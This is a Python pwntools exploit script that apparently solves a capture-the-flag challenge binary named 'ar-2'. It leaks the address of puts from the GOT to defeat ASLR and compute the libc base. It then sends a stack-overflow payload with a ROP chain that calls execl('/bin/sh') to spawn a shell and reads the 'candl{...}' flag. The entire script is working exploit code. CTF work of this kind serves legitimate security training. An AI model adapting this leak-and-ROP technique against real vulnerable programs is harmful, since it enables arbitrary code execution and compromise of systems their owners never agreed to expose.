from pwn import *
import re

elf = ELF('./ar-2')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
io = elf.process()

# get GOT entry for puts
puts_got = elf.got['puts']

# gadgets
pop_rdi = 0x400a33
pop_rsi_r15 = 0x400a31
ret = 0x400681

# find the leak
io.sendlineafter(b"(N, in decimal)?", b"8")
io.sendlineafter(b"0xffffde01)?", hex(puts_got).encode())
io.recvuntil(b"from 0x")
io.recvline()
leak = u64(io.recv(8))

# calculate libc base
libc_base = leak - libc.symbols['puts']

# calculated addresses using the offset
bin_sh = libc_base + next(libc.search(b"/bin/sh"))
execl = libc_base + libc.symbols['execl']

payload = b"A" * 136 # padding

# execl("/bin/sh", 0)
payload += p64(ret)
payload += p64(pop_rdi)
payload += p64(bin_sh)
payload += p64(pop_rsi_r15)
payload += p64(0)
payload += p64(0) # junk for r15
payload += p64(execl) # execl because no pop rdx gadget for execve's 3rd arg


io.sendlineafter(b"name:", payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
